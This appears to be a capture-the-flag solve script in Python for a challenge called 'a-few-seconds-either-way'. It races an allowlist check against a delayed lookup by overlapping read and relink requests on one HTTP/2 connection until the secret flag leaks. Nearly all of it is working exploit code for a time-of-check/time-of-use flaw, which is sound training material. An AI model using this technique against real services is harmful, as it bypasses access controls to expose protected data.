#!/usr/bin/env python3
"""Race the File Vault allowlist check against its delayed lookup.

Usage:
  python3 solve.py --base-url 'https://challenge.example' --cookie 'session=...'
"""

from __future__ import annotations

import argparse
import asyncio
import json
from typing import Any

import httpx


PATH = "/challenges/a-few-seconds-either-way/vault"


async def json_post(client: httpx.AsyncClient, url: str,
                    data: dict[str, str]) -> dict[str, Any]:
    response = await client.post(url, json=data)
    response.raise_for_status()
    return response.json()


async def attempt(base_url: str, cookie: str | None, delay: float) -> dict[str, Any]:
    headers = {"Cookie": cookie} if cookie else {}
    read_url = base_url.rstrip("/") + PATH + "/read"
    update_url = base_url.rstrip("/") + PATH + "/update"
    # The vault is scoped to a frontend connection.  HTTP/2 lets the two
    # endpoint requests overlap as streams *on the same warmed connection*.
    async with httpx.AsyncClient(http2=True, headers=headers, timeout=10) as client:
        warm = await client.post(read_url, json={"key": "internal"})
        warm.raise_for_status()
        if warm.http_version != "HTTP/2":
            raise RuntimeError(f"target did not negotiate HTTP/2 ({warm.http_version})")
        read_task = asyncio.create_task(json_post(client, read_url, {"key": "public"}))
        await asyncio.sleep(delay)
        update = await json_post(client, update_url,
                                 {"key": "public", "link_to": "secret"})
        return {"read": await read_task, "update": update}


def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument("--base-url", required=True, help="origin serving the challenge")
    parser.add_argument("--cookie", help="complete session Cookie header, if required")
    parser.add_argument("--delay", type=float, default=0.030,
                        help="seconds after launching read to retarget public (default: 0.030)")
    parser.add_argument("--attempts", type=int, default=20,
                        help="number of fresh connection races (default: 20)")
    args = parser.parse_args()
    if not 0.0 <= args.delay < 0.150:
        parser.error("--delay must fall inside the server's 150 ms TOCTOU window")
    if args.attempts < 1:
        parser.error("--attempts must be positive")
    for n in range(1, args.attempts + 1):
        output = asyncio.run(attempt(args.base_url, args.cookie, args.delay))
        value = output.get("read", {}).get("value")
        if isinstance(value, str) and "POCTF{" in value:
            print(json.dumps(output, indent=2, sort_keys=True))
            print(f"[+] FLAG: {value}")
            return
        print(f"[-] attempt {n}/{args.attempts}: race landed on separate vault state")
    raise SystemExit("no shared-worker race won; vary --delay (for example 0.040 or 0.110)")


if __name__ == "__main__":
    main()
